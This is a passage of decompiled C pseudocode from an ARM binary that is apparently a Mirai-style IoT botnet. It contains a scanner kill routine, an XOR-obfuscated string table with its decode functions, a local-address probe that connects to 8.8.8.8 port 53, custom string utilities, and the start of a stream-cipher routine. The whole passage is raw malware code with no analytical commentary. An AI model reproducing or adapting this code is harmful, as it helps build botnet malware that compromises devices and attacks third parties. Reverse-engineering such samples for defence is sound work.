              }
            }
          }
LAB_00019f18:
          local_740 = local_740 + 1;
        } while (local_740 < 0x80);
      } while( true );
    }
    close(rsck);
  }
LAB_00019f3c:
  exit(0);
LAB_0001ac98:
  if (iVar3 == 0) goto LAB_00019f18;
  goto LAB_0001a1f4;
}

// Function: scanner_kill @ 0001aca4

void scanner_kill(void)

{
  kill(scanner_pid,9);
  return;
}

// Function: toggle_obf @ 0001acb8

void toggle_obf(int param_1)

{
  byte bVar1;
  undefined4 uVar2;
  int iVar3;
  
  uVar2 = table_key;
  if (*(short *)(table + param_1 * 8 + 4) == 0) {
    return;
  }
  bVar1 = (byte)table_key;
  iVar3 = 0;
  do {
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ bVar1;
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 8);
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x10);
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x18);
    iVar3 = iVar3 + 1;
  } while (iVar3 < (int)(uint)*(ushort *)(table + param_1 * 8 + 4));
  return;
}

// Function: table_init @ 0001ad48

void table_init(void)

{
  void *pvVar1;
  
  pvVar1 = malloc(0x1e);
  util_memcpy(pvVar1,&DAT_0007d400,0x1e);
  table._28_2_ = 0x1e;
  table._24_4_ = pvVar1;
  pvVar1 = malloc(2);
  util_memcpy(pvVar1,&DAT_0007d414,2);
  table._36_2_ = 2;
  table._32_4_ = pvVar1;
  pvVar1 = malloc(0x1d);
  util_memcpy(pvVar1,&DAT_0007d418,0x1d);
  table._148_2_ = 0x1d;
  table._144_4_ = pvVar1;
  pvVar1 = malloc(2);
  util_memcpy(pvVar1,&DAT_0007d430,2);
  table._156_2_ = 2;
  table._152_4_ = pvVar1;
  pvVar1 = malloc(0xf);
  util_memcpy(pvVar1,&DAT_0007d434,0xf);
  table._20_2_ = 0xf;
  table._16_4_ = pvVar1;
  pvVar1 = malloc(0x1d);
  util_memcpy(pvVar1,&DAT_0007d444,0x1d);
  table._44_2_ = 0x1d;
  table._40_4_ = pvVar1;
  pvVar1 = malloc(7);
  util_memcpy(pvVar1,"\rRPMA\r\"",7);
  table._52_2_ = 7;
  table._48_4_ = pvVar1;
  pvVar1 = malloc(5);
  util_memcpy(pvVar1,"\rGZG\"",5);
  table._60_2_ = 5;
  table._56_4_ = pvVar1;
  pvVar1 = malloc(0xb);
  util_memcpy(pvVar1,&DAT_0007d474,0xb);
  table._68_2_ = 0xb;
  table._64_4_ = pvVar1;
  pvVar1 = malloc(4);
  util_memcpy(pvVar1,&DAT_0007d480,4);
  table._76_2_ = 4;
  table._72_4_ = pvVar1;
  pvVar1 = malloc(7);
  util_memcpy(pvVar1,&DAT_0007d488,7);
  table._84_2_ = 7;
  table._80_4_ = pvVar1;
  pvVar1 = malloc(8);
  util_memcpy(pvVar1,"\rQVCVWQ\"",8);
  table._92_2_ = 8;
  table._88_4_ = pvVar1;
  pvVar1 = malloc(0xd);
  util_memcpy(pvVar1,&DAT_0007d49c,0xd);
  table._100_2_ = 0xd;
  table._96_4_ = pvVar1;
  pvVar1 = malloc(10);
  util_memcpy(pvVar1,"jvvrdnmmf\"",10);
  table._108_2_ = 10;
  table._104_4_ = pvVar1;
  pvVar1 = malloc(10);
  util_memcpy(pvVar1,"nmnlmevdm\"",10);
  table._116_2_ = 10;
  table._112_4_ = pvVar1;
  pvVar1 = malloc(0x21);
  util_memcpy(pvVar1,&DAT_0007d4c4,0x21);
  table._124_2_ = 0x21;
  table._120_4_ = pvVar1;
  pvVar1 = malloc(8);
  util_memcpy(pvVar1,"XMNNCPF\"",8);
  table._132_2_ = 8;
  table._128_4_ = pvVar1;
  pvVar1 = malloc(0xb);
  util_memcpy(pvVar1,"egvnmacnkr\"",0xb);
  table._140_2_ = 0xb;
  table._136_4_ = pvVar1;
  pvVar1 = malloc(6);
  util_memcpy(pvVar1,"QJGNN\"",6);
  table._164_2_ = 6;
  table._160_4_ = pvVar1;
  pvVar1 = malloc(7);
  util_memcpy(pvVar1,"GLC@NG\"",7);
  table._172_2_ = 7;
  table._168_4_ = pvVar1;
  pvVar1 = malloc(7);
  util_memcpy(pvVar1,"Q[QVGO\"",7);
  table._180_2_ = 7;
  table._176_4_ = pvVar1;
  pvVar1 = malloc(3);
  util_memcpy(pvVar1,&DAT_0007d518,3);
  table._188_2_ = 3;
  table._184_4_ = pvVar1;
  pvVar1 = malloc(0x13);
  util_memcpy(pvVar1,&DAT_0007d51c,0x13);
  table._196_2_ = 0x13;
  table._192_4_ = pvVar1;
  pvVar1 = malloc(0x18);
  util_memcpy(pvVar1,&DAT_0007d530,0x18);
  table._204_2_ = 0x18;
  table._200_4_ = pvVar1;
  pvVar1 = malloc(9);
  util_memcpy(pvVar1,"LAMPPGAV\"",9);
  table._212_2_ = 9;
  table._208_4_ = pvVar1;
  pvVar1 = malloc(0x10);
  util_memcpy(pvVar1,&DAT_0007d558,0x10);
  table._220_2_ = 0x10;
  table._216_4_ = pvVar1;
  pvVar1 = malloc(0x16);
  util_memcpy(pvVar1,&DAT_0007d56c,0x16);
  table._228_2_ = 0x16;
  table._224_4_ = pvVar1;
  pvVar1 = malloc(0x15);
  util_memcpy(pvVar1,&DAT_0007d584,0x15);
  table._236_2_ = 0x15;
  table._232_4_ = pvVar1;
  pvVar1 = malloc(0x11);
  util_memcpy(pvVar1,&DAT_0007d59c,0x11);
  table._244_2_ = 0x11;
  table._240_4_ = pvVar1;
  pvVar1 = malloc(0xc);
  util_memcpy(pvVar1,&DAT_0007d5b0,0xc);
  table._252_2_ = 0xc;
  table._248_4_ = pvVar1;
  pvVar1 = malloc(0x17);
  util_memcpy(pvVar1,&DAT_0007d5c0,0x17);
  table._260_2_ = 0x17;
  table._256_4_ = pvVar1;
  pvVar1 = malloc(0x53);
  util_memcpy(pvVar1,&DAT_0007d5d8,0x53);
  table._268_2_ = 0x53;
  table._264_4_ = pvVar1;
  pvVar1 = malloc(0x20);
  util_memcpy(pvVar1,&DAT_0007d62c,0x20);
  table._276_2_ = 0x20;
  table._272_4_ = pvVar1;
  pvVar1 = malloc(0x30);
  util_memcpy(pvVar1,&DAT_0007d650,0x30);
  table._284_2_ = 0x30;
  table._280_4_ = pvVar1;
  pvVar1 = malloc(0xc);
  util_memcpy(pvVar1,&DAT_0007d684,0xc);
  table._292_2_ = 0xc;
  table._288_4_ = pvVar1;
  pvVar1 = malloc(9);
  util_memcpy(pvVar1,&DAT_0007d694,9);
  table._300_2_ = 9;
  table._296_4_ = pvVar1;
  pvVar1 = malloc(10);
  util_memcpy(pvVar1,&DAT_0007d6a0,10);
  table._308_2_ = 10;
  table._304_4_ = pvVar1;
  pvVar1 = malloc(0xc);
  util_memcpy(pvVar1,&DAT_0007d6ac,0xc);
  table._316_2_ = 0xc;
  table._312_4_ = pvVar1;
  pvVar1 = malloc(0x10);
  util_memcpy(pvVar1,&DAT_0007d6bc,0x10);
  table._324_2_ = 0x10;
  table._320_4_ = pvVar1;
  pvVar1 = malloc(0x13);
  util_memcpy(pvVar1,&DAT_0007d6d0,0x13);
  table._332_2_ = 0x13;
  table._328_4_ = pvVar1;
  pvVar1 = malloc(8);
  util_memcpy(pvVar1,"AJWLIGF\"",8);
  table._340_2_ = 8;
  table._336_4_ = pvVar1;
  pvVar1 = malloc(0xb);
  util_memcpy(pvVar1,&DAT_0007d5cc,0xb);
  table._348_2_ = 0xb;
  table._344_4_ = pvVar1;
  pvVar1 = malloc(0xc);
  util_memcpy(pvVar1,&DAT_0007d6f0,0xc);
  table._356_2_ = 0xc;
  table._352_4_ = pvVar1;
  pvVar1 = malloc(0x12);
  util_memcpy(pvVar1,&DAT_0007d700,0x12);
  table._364_2_ = 0x12;
  table._360_4_ = pvVar1;
  pvVar1 = malloc(0x19);
  util_memcpy(pvVar1,&DAT_0007d714,0x19);
  table._372_2_ = 0x19;
  table._368_4_ = pvVar1;
  pvVar1 = malloc(0x6f);
  util_memcpy(pvVar1,&DAT_0007d730,0x6f);
  table._380_2_ = 0x6f;
  table._376_4_ = pvVar1;
  pvVar1 = malloc(0x6f);
  util_memcpy(pvVar1,&DAT_0007d7a0,0x6f);
  table._388_2_ = 0x6f;
  table._384_4_ = pvVar1;
  pvVar1 = malloc(0x6e);
  util_memcpy(pvVar1,&DAT_0007d810,0x6e);
  table._396_2_ = 0x6e;
  table._392_4_ = pvVar1;
  pvVar1 = malloc(0x6e);
  util_memcpy(pvVar1,&DAT_0007d880,0x6e);
  table._404_2_ = 0x6e;
  table._400_4_ = pvVar1;
  pvVar1 = malloc(0x75);
  util_memcpy(pvVar1,&DAT_0007d8f0,0x75);
  table._408_4_ = pvVar1;
  table._412_2_ = 0x75;
  return;
}

// Function: table_unlock_val @ 0001b54c

void table_unlock_val(int param_1)

{
  byte bVar1;
  undefined4 uVar2;
  int iVar3;
  
  uVar2 = table_key;
  if (*(short *)(table + param_1 * 8 + 4) == 0) {
    return;
  }
  bVar1 = (byte)table_key;
  iVar3 = 0;
  do {
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ bVar1;
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 8);
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x10);
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x18);
    iVar3 = iVar3 + 1;
  } while (iVar3 < (int)(uint)*(ushort *)(table + param_1 * 8 + 4));
  return;
}

// Function: table_lock_val @ 0001b550

void table_lock_val(int param_1)

{
  byte bVar1;
  undefined4 uVar2;
  int iVar3;
  
  uVar2 = table_key;
  if (*(short *)(table + param_1 * 8 + 4) == 0) {
    return;
  }
  bVar1 = (byte)table_key;
  iVar3 = 0;
  do {
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ bVar1;
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 8);
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x10);
    *(byte *)(*(int *)(table + param_1 * 8) + iVar3) =
         *(byte *)(*(int *)(table + param_1 * 8) + iVar3) ^ (byte)((uint)uVar2 >> 0x18);
    iVar3 = iVar3 + 1;
  } while (iVar3 < (int)(uint)*(ushort *)(table + param_1 * 8 + 4));
  return;
}

// Function: table_retrieve_val @ 0001b554

undefined4 table_retrieve_val(int param_1,uint *param_2,undefined1 *param_3)

{
  undefined4 uVar1;
  
  if (param_2 != (uint *)0x0) {
    param_3 = table + param_1 * 8;
  }
  uVar1 = *(undefined4 *)(table + param_1 * 8);
  if (param_2 != (uint *)0x0) {
    *param_2 = (uint)*(ushort *)(param_3 + 4);
  }
  return uVar1;
}

// Function: util_strlen @ 0001b574

int util_strlen(char *param_1)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  
  if (*param_1 == '\0') {
    return 0;
  }
  iVar2 = 0;
  pcVar3 = param_1 + 1;
  do {
    cVar1 = *pcVar3;
    iVar2 = iVar2 + 1;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  return iVar2;
}

// Function: util_strncmp @ 0001b59c

undefined4 util_strncmp(byte *param_1,byte *param_2,int param_3)

{
  byte bVar1;
  byte bVar2;
  byte *pbVar3;
  uint uVar4;
  uint uVar5;
  
  uVar5 = (uint)*param_1;
  if (uVar5 != 0) {
    uVar5 = 0;
    pbVar3 = param_1 + 1;
    do {
      bVar1 = *pbVar3;
      uVar5 = uVar5 + 1;
      pbVar3 = pbVar3 + 1;
    } while (bVar1 != 0);
  }
  uVar4 = (uint)*param_2;
  if (uVar4 != 0) {
    uVar4 = 0;
    pbVar3 = param_2 + 1;
    do {
      bVar1 = *pbVar3;
      uVar4 = uVar4 + 1;
      pbVar3 = pbVar3 + 1;
    } while (bVar1 != 0);
  }
  if ((int)uVar5 <= (int)uVar4) {
    uVar4 = uVar5;
  }
  if (param_3 <= (int)uVar4) {
    pbVar3 = param_1;
    do {
      if (pbVar3 == param_1 + param_3) {
        return 1;
      }
      bVar1 = *pbVar3;
      bVar2 = *param_2;
      pbVar3 = pbVar3 + 1;
      param_2 = param_2 + 1;
    } while (bVar1 == bVar2);
  }
  return 0;
}

// Function: util_strcmp @ 0001b628

undefined4 util_strcmp(char *param_1,char *param_2)

{
  char cVar1;
  char cVar2;
  char *pcVar3;
  int iVar4;
  int iVar5;
  
  if (*param_1 == '\0') {
    iVar4 = 0;
    if (*param_2 == '\0') {
      iVar4 = 0;
      goto LAB_0001b680;
    }
  }
  else {
    iVar4 = 0;
    pcVar3 = param_1 + 1;
    do {
      cVar1 = *pcVar3;
      iVar4 = iVar4 + 1;
      pcVar3 = pcVar3 + 1;
    } while (cVar1 != '\0');
    if (*param_2 == '\0') {
      return 0;
    }
  }
  iVar5 = 0;
  pcVar3 = param_2 + 1;
  do {
    cVar1 = *pcVar3;
    iVar5 = iVar5 + 1;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  if (iVar5 != iVar4) {
    return 0;
  }
LAB_0001b680:
  pcVar3 = param_1;
  do {
    if (pcVar3 == param_1 + iVar4) {
      return 1;
    }
    cVar1 = *pcVar3;
    cVar2 = *param_2;
    param_2 = param_2 + 1;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 == cVar2);
  return 0;
}

// Function: util_strcpy @ 0001b6c0

void util_strcpy(undefined4 *param_1,char *param_2)

{
  char cVar1;
  uint uVar2;
  undefined4 *puVar3;
  uint uVar4;
  char *pcVar5;
  uint uVar6;
  char *pcVar7;
  bool bVar8;
  bool bVar9;
  
  pcVar7 = param_2 + 1;
  if (*param_2 == '\0') {
    uVar2 = 0;
  }
  else {
    uVar2 = 0;
    pcVar5 = pcVar7;
    do {
      uVar6 = uVar2;
      cVar1 = *pcVar5;
      uVar2 = uVar6 + 1;
      pcVar5 = pcVar5 + 1;
    } while (cVar1 != '\0');
    uVar4 = (int)param_1 - (int)pcVar7;
    bVar9 = 1 < uVar4;
    bVar8 = uVar4 == 2;
    if (2 < uVar4) {
      bVar9 = 4 < uVar2;
      bVar8 = uVar2 == 5;
    }
    if (bVar9 && !bVar8) {
      uVar6 = uVar6 + 2;
      puVar3 = param_1;
      pcVar7 = param_2;
      do {
        pcVar5 = pcVar7 + 4;
        *puVar3 = *(undefined4 *)pcVar7;
        puVar3 = puVar3 + 1;
        pcVar7 = pcVar5;
      } while (pcVar5 != param_2 + (uVar6 & 0xfffffffc));
      uVar4 = uVar6 & 0xfffffffc;
      if (uVar6 != uVar4) {
        *(char *)((int)param_1 + uVar4) = param_2[uVar4];
        if (uVar2 != uVar4) {
          *(char *)((int)param_1 + uVar4 + 1) = param_2[uVar4 + 1];
          if (uVar2 - uVar4 != 1) {
            *(char *)((int)param_1 + uVar4 + 2) = param_2[uVar4 + 2];
          }
          return;
        }
        return;
      }
      return;
    }
  }
  pcVar5 = (char *)((int)param_1 + -1);
  while( true ) {
    pcVar5 = pcVar5 + 1;
    *pcVar5 = pcVar7[-1];
    if (pcVar7 == param_2 + uVar2 + 1) break;
    pcVar7 = pcVar7 + 1;
  }
  return;
}

// Function: util_memcpy @ 0001b794

void util_memcpy(undefined4 *param_1,undefined4 *param_2,uint param_3)

{
  undefined1 *puVar1;
  int iVar2;
  undefined4 *puVar3;
  uint uVar5;
  uint uVar6;
  undefined4 *puVar7;
  bool bVar8;
  bool bVar9;
  undefined4 *puVar4;
  
  if (param_3 == 0) {
    return;
  }
  iVar2 = (int)param_2 + 1;
  uVar6 = (int)param_1 - iVar2;
  uVar5 = param_3 - 1;
  bVar9 = 1 < uVar6;
  bVar8 = uVar6 == 2;
  if (2 < uVar6) {
    bVar9 = 4 < uVar5;
    bVar8 = uVar5 == 5;
  }
  if (!bVar9 || bVar8) {
    puVar1 = (undefined1 *)((int)param_1 + -1);
    while( true ) {
      puVar1 = puVar1 + 1;
      *puVar1 = *(undefined1 *)(iVar2 + -1);
      if (iVar2 == (int)param_2 + param_3) break;
      iVar2 = iVar2 + 1;
    }
    return;
  }
  puVar3 = param_2;
  puVar7 = param_1;
  do {
    puVar4 = puVar3 + 1;
    *puVar7 = *puVar3;
    puVar3 = puVar4;
    puVar7 = puVar7 + 1;
  } while (puVar4 != (undefined4 *)((param_3 & 0xfffffffc) + (int)param_2));
  uVar6 = param_3 & 0xfffffffc;
  if (param_3 != uVar6) {
    *(undefined1 *)((int)param_1 + uVar6) = *(undefined1 *)((int)param_2 + uVar6);
    if (uVar5 != uVar6) {
      *(undefined1 *)((int)param_1 + uVar6 + 1) = *(undefined1 *)((int)param_2 + uVar6 + 1);
      if (uVar5 - uVar6 != 1) {
        *(undefined1 *)((int)param_1 + uVar6 + 2) = *(undefined1 *)((int)param_2 + uVar6 + 2);
      }
      return;
    }
    return;
  }
  return;
}

// Function: util_zero @ 0001b838

void util_zero(void *param_1,size_t param_2)

{
  if (param_2 == 0) {
    return;
  }
  memset(param_1,0,param_2);
  return;
}

// Function: util_atoi @ 0001b848

uint util_atoi(byte *param_1,int param_2)

{
  bool bVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  byte *pbVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  undefined8 uVar9;
  
  do {
    while( true ) {
      pbVar5 = param_1;
      param_1 = pbVar5 + 1;
      uVar4 = (uint)*pbVar5;
      if (10 < uVar4) break;
      if (uVar4 < 9) {
        uVar6 = 0x7fffffff;
        bVar1 = false;
        goto LAB_0001b878;
      }
    }
  } while (uVar4 == 0x20);
  if (uVar4 == 0x2d) {
    uVar6 = 0x80000000;
    uVar4 = (uint)pbVar5[1];
    param_1 = pbVar5 + 2;
    bVar1 = true;
  }
  else {
    uVar6 = 0x7fffffff;
    if (uVar4 == 0x2b) {
      param_1 = pbVar5 + 2;
      uVar4 = (uint)pbVar5[1];
    }
    bVar1 = false;
  }
LAB_0001b878:
  uVar9 = __aeabi_uidivmod(uVar6,param_2);
  iVar7 = 0;
  uVar8 = 0;
  do {
    uVar2 = uVar4 - 0x30;
    if (9 < uVar2) {
      if (0x19 < (uVar4 & 0xffffffdf) - 0x41) {
LAB_0001b93c:
        if ((iVar7 != -1) && (uVar6 = uVar8, bVar1)) {
          uVar6 = -uVar8;
        }
        return uVar6;
      }
      if ((uVar4 - 0x41 & 0xff) < 0x1a) {
        iVar3 = 0x37;
      }
      else {
        iVar3 = 0x57;
      }
      uVar2 = uVar4 - iVar3;
    }
    if (param_2 <= (int)uVar2) goto LAB_0001b93c;
    if (((uint)uVar9 < uVar8 || iVar7 < 0) ||
       ((int)((ulonglong)uVar9 >> 0x20) < (int)uVar2 && uVar8 == (uint)uVar9)) {
      iVar7 = -1;
    }
    else {
      uVar8 = uVar8 * param_2 + uVar2;
      iVar7 = 1;
    }
    uVar4 = (uint)*param_1;
    param_1 = param_1 + 1;
  } while( true );
}

// Function: util_itoa @ 0001b97c

undefined2 * util_itoa(uint param_1,uint param_2,undefined2 *param_3)

{
  bool bVar1;
  char *__src;
  uint uVar2;
  char *pcVar3;
  uint uVar4;
  int iVar5;
  undefined1 *puVar6;
  int iVar7;
  longlong lVar8;
  char acStack_49 [33];
  undefined1 local_28 [4];
  int local_24;
  
  local_24 = *DAT_0001ba98;
  if (param_3 == (undefined2 *)0x0) goto LAB_0001ba50;
  if (param_1 == 0) {
    *param_3 = 0x30;
    goto LAB_0001ba50;
  }
  uVar4 = param_1 >> 0x1f;
  if (param_2 != 10) {
    uVar4 = 0;
  }
  puVar6 = local_28 + 1;
  if (uVar4 != 0) {
    param_1 = -param_1;
  }
  local_28[1] = 0;
  if (uVar4 != 0) {
    uVar4 = 1;
  }
  iVar5 = 0x20;
  do {
    iVar7 = iVar5;
    lVar8 = __aeabi_uidivmod(param_1,param_2);
    iVar5 = (int)((ulonglong)lVar8 >> 0x20);
    if (lVar8 < 0xa00000000) {
      uVar2 = iVar5 + 0x30;
    }
    else {
      uVar2 = iVar5 + 0x37;
    }
    puVar6 = puVar6 + -1;
    *puVar6 = (char)uVar2;
    bVar1 = param_2 <= param_1;
    param_1 = (uint)lVar8;
    iVar5 = iVar7 + -1;
  } while (bVar1);
  if (uVar4 == 0) {
    __src = acStack_49 + iVar7 + 1;
    if ((uVar2 & 0xff) != 0) goto LAB_0001ba30;
    iVar5 = 0;
  }
  else {
    __src = acStack_49 + iVar7;
    acStack_49[iVar7] = '-';
LAB_0001ba30:
    iVar5 = 0;
    pcVar3 = __src;
    do {
      pcVar3 = pcVar3 + 1;
      iVar5 = iVar5 + 1;
    } while (*pcVar3 != '\0');
  }
  memcpy(param_3,__src,iVar5 + 1);
LAB_0001ba50:
  if (local_24 == *DAT_0001ba98) {
    return param_3;
  }
  __stack_chk_fail();
}

// Function: util_memsearch @ 0001ba9c

char * util_memsearch(int param_1,int param_2,int param_3,int param_4)

{
  char *pcVar1;
  char *pcVar2;
  int iVar3;
  
  if ((param_4 <= param_2) && (0 < param_2)) {
    iVar3 = 0;
    pcVar1 = (char *)(param_1 + -1);
    do {
      pcVar2 = pcVar1 + 1;
      if (*pcVar2 == *(char *)(param_3 + iVar3)) {
        iVar3 = iVar3 + 1;
        if (param_4 == iVar3) {
          return pcVar1 + (2 - param_1);
        }
      }
      else {
        iVar3 = 0;
      }
      pcVar1 = pcVar2;
    } while (pcVar2 != (char *)(param_1 + -1) + param_2);
    return (char *)0xffffffff;
  }
  return (char *)0xffffffff;
}

// Function: util_stristr @ 0001bb08

int util_stristr(byte *param_1,int param_2,byte *param_3)

{
  byte bVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  byte *pbVar5;
  uint uVar6;
  byte *pbVar7;
  
  uVar3 = (uint)*param_3;
  if (uVar3 == 0) {
    iVar4 = 0;
  }
  else {
    iVar4 = 0;
    pbVar5 = param_3 + 1;
    do {
      bVar1 = *pbVar5;
      iVar4 = iVar4 + 1;
      pbVar5 = pbVar5 + 1;
    } while (bVar1 != 0);
  }
  if (0 < param_2) {
    iVar2 = 0;
    pbVar5 = param_1;
    while( true ) {
      pbVar7 = pbVar5 + 1;
      uVar6 = (uint)*pbVar5;
      if (uVar6 - 0x41 < 0x1a) {
        uVar6 = uVar6 | 0x60;
      }
      if (uVar3 - 0x41 < 0x1a) {
        uVar3 = uVar3 | 0x60;
      }
      if (uVar6 == uVar3) {
        iVar2 = iVar2 + 1;
        if (iVar2 == iVar4) {
          return (int)pbVar7 - (int)param_1;
        }
      }
      else {
        iVar2 = 0;
      }
      if (pbVar7 == param_1 + param_2) break;
      uVar3 = (uint)param_3[iVar2];
      pbVar5 = pbVar7;
    }
  }
  return -1;
}

// Function: util_local_addr @ 0001bba0

void util_local_addr(void)

{
  int *piVar1;
  int __fd;
  undefined4 uVar2;
  socklen_t local_28;
  sockaddr local_24;
  int local_14;
  
  local_14 = *DAT_0001bc50;
  local_28 = 0x10;
  piVar1 = __errno_location();
  *piVar1 = 0;
  __fd = socket(2,2,0);
  if (__fd == -1) {
    uVar2._0_1_ = '\0';
    uVar2._1_1_ = '\0';
    uVar2._2_1_ = '\0';
    uVar2._3_1_ = '\0';
  }
  else {
    builtin_strncpy(local_24.sa_data + 2,"\b\b\b\b",4);
    local_24.sa_family = 2;
    local_24.sa_data[0] = '\0';
    local_24.sa_data[1] = '5';
    connect(__fd,&local_24,0x10);
    getsockname(__fd,&local_24,&local_28);
    close(__fd);
    uVar2 = local_24.sa_data._2_4_;
  }
  if (local_14 != *DAT_0001bc50) {
    __stack_chk_fail(uVar2);
  }
  return;
}

// Function: util_fdgets @ 0001bc54

char * util_fdgets(char *param_1,int param_2,int param_3)

{
  char cVar1;
  ssize_t sVar2;
  char *__buf;
  int iVar3;
  
  iVar3 = 0;
  __buf = param_1;
  while( true ) {
    sVar2 = read(param_3,__buf,1);
    if (sVar2 != 1) {
      if (iVar3 == 0) {
        param_1 = (char *)0x0;
      }
      return param_1;
    }
    iVar3 = iVar3 + 1;
    if (param_2 <= iVar3) break;
    cVar1 = *__buf;
    __buf = __buf + 1;
    if (cVar1 == '\n') {
      return param_1;
    }
  }
  return param_1;
}

// Function: mrx_rng_next @ 0001bcbc

void mrx_rng_next(uint *param_1)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  
  uVar1 = *param_1;
  uVar3 = param_1[2];
  param_1[2] = param_1[1];
  uVar2 = param_1[3] ^ param_1[3] << 0xb;
  param_1[3] = uVar3;
  param_1[1] = uVar1;
  *param_1 = uVar1 ^ uVar1 >> 0x13 ^ uVar2 ^ uVar2 >> 8;
  return;
}

// Function: mrx_rng_init @ 0001bcf0

void mrx_rng_init(uint *param_1,uint param_2,int param_3)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  
  uVar4 = param_3 * -0x61c88647 + 0x9e3779b9U ^ param_2;
  uVar1 = param_3 * 0x1000193 ^ (param_2 >> 0x19 | param_2 << 7) ^ 0x243f6a88;
  uVar5 = (param_3 << 0x10 | param_2 >> 0x10) ^ 0x27d4eb2f;
  uVar3 = param_2 * -0x7a143595 + param_3 + 0xc2b2ae35;
  uVar2 = uVar1 ^ uVar1 << 0xb;
  uVar6 = uVar5 ^ uVar5 << 0xb;
  if (((uVar4 == 0 && uVar1 == 0) && uVar3 == 0) && uVar5 == 0) {
    uVar4 = 0x1234567;
  }
  uVar3 = uVar3 ^ uVar3 * 0x800;
  uVar1 = uVar6 ^ uVar6 >> 8 ^ uVar4;
  uVar6 = uVar1 ^ uVar4 >> 0x13;
  uVar4 = uVar4 ^ uVar4 << 0xb;
  uVar3 = uVar3 ^ uVar3 >> 8 ^ uVar6;
  uVar5 = uVar3 ^ uVar1 >> 0x13;
  uVar1 = uVar2 ^ uVar2 >> 8 ^ uVar5;
  uVar6 = uVar6 ^ uVar6 << 0xb;
  uVar2 = uVar1 ^ uVar3 >> 0x13;
  uVar5 = uVar5 ^ uVar5 << 0xb;
  uVar4 = uVar4 ^ uVar4 >> 8 ^ uVar2;
  uVar3 = uVar4 ^ uVar1 >> 0x13;
  uVar1 = uVar6 ^ uVar6 >> 8 ^ uVar3;
  uVar2 = uVar2 ^ uVar2 << 0xb;
  uVar6 = uVar1 ^ uVar4 >> 0x13;
  uVar3 = uVar3 ^ uVar3 << 0xb;
  uVar4 = uVar5 ^ uVar5 >> 8 ^ uVar6;
  uVar1 = uVar4 ^ uVar1 >> 0x13;
  uVar2 = uVar2 ^ uVar2 >> 8 ^ uVar1;
  uVar6 = uVar6 ^ uVar6 << 0xb;
  uVar5 = uVar2 ^ uVar4 >> 0x13;
  uVar1 = uVar1 ^ uVar1 << 0xb;
  uVar4 = uVar3 ^ uVar3 >> 8 ^ uVar5;
  uVar2 = uVar4 ^ uVar2 >> 0x13;
  uVar3 = uVar6 ^ uVar6 >> 8 ^ uVar2;
  uVar5 = uVar5 ^ uVar5 << 0xb;
  uVar6 = uVar3 ^ uVar4 >> 0x13;
  uVar2 = uVar2 ^ uVar2 << 0xb;
  uVar4 = uVar1 ^ uVar1 >> 8 ^ uVar6;
  uVar3 = uVar4 ^ uVar3 >> 0x13;
  uVar1 = uVar5 ^ uVar5 >> 8 ^ uVar3;
  uVar6 = uVar6 ^ uVar6 << 0xb;
  uVar5 = uVar1 ^ uVar4 >> 0x13;
  uVar3 = uVar3 ^ uVar3 << 0xb;
  uVar2 = uVar2 ^ uVar2 >> 8 ^ uVar5;
  uVar7 = uVar2 ^ uVar1 >> 0x13;
  uVar4 = uVar6 ^ uVar6 >> 8 ^ uVar7;
  uVar5 = uVar5 ^ uVar5 << 0xb;
  uVar1 = uVar4 ^ uVar2 >> 0x13;
  uVar7 = uVar7 ^ uVar7 << 0xb;
  uVar2 = uVar3 ^ uVar3 >> 8 ^ uVar1;
  uVar4 = uVar2 ^ uVar4 >> 0x13;
  uVar3 = uVar5 ^ uVar5 >> 8 ^ uVar4;
  param_1[3] = uVar1;
  uVar1 = uVar3 ^ uVar2 >> 0x13;
  param_1[2] = uVar4;
  param_1[1] = uVar1;
  *param_1 = uVar7 ^ uVar7 >> 8 ^ uVar1 ^ uVar3 >> 0x13;
  param_1[4] = 0;
  *(undefined1 *)(param_1 + 5) = 0;
  return;
}

// Function: mrx_crypt @ 0001be84

void mrx_crypt(uint *param_1,int param_2,int param_3)

{
  byte *pbVar1;
  byte bVar2;
  uint uVar3;
  char cVar4;
  uint uVar5;
  byte *pbVar6;
  
  if (param_3 < 1) {
    return;
  }
  pbVar1 = (byte *)(param_2 + -1);
  cVar4 = (char)param_1[5];
  pbVar6 = pbVar1 + param_3;
  do {
    if (cVar4 == '\0') {
      uVar5 = *param_1;
      uVar3 = param_1[3];
      param_1[3] = param_1[2];
      uVar3 = uVar3 ^ uVar3 << 0xb;
      *(undefined1 *)(param_1 + 5) = 4;
      uVar3 = uVar5 ^ uVar5 >> 0x13 ^ uVar3 ^ uVar3 >> 8;
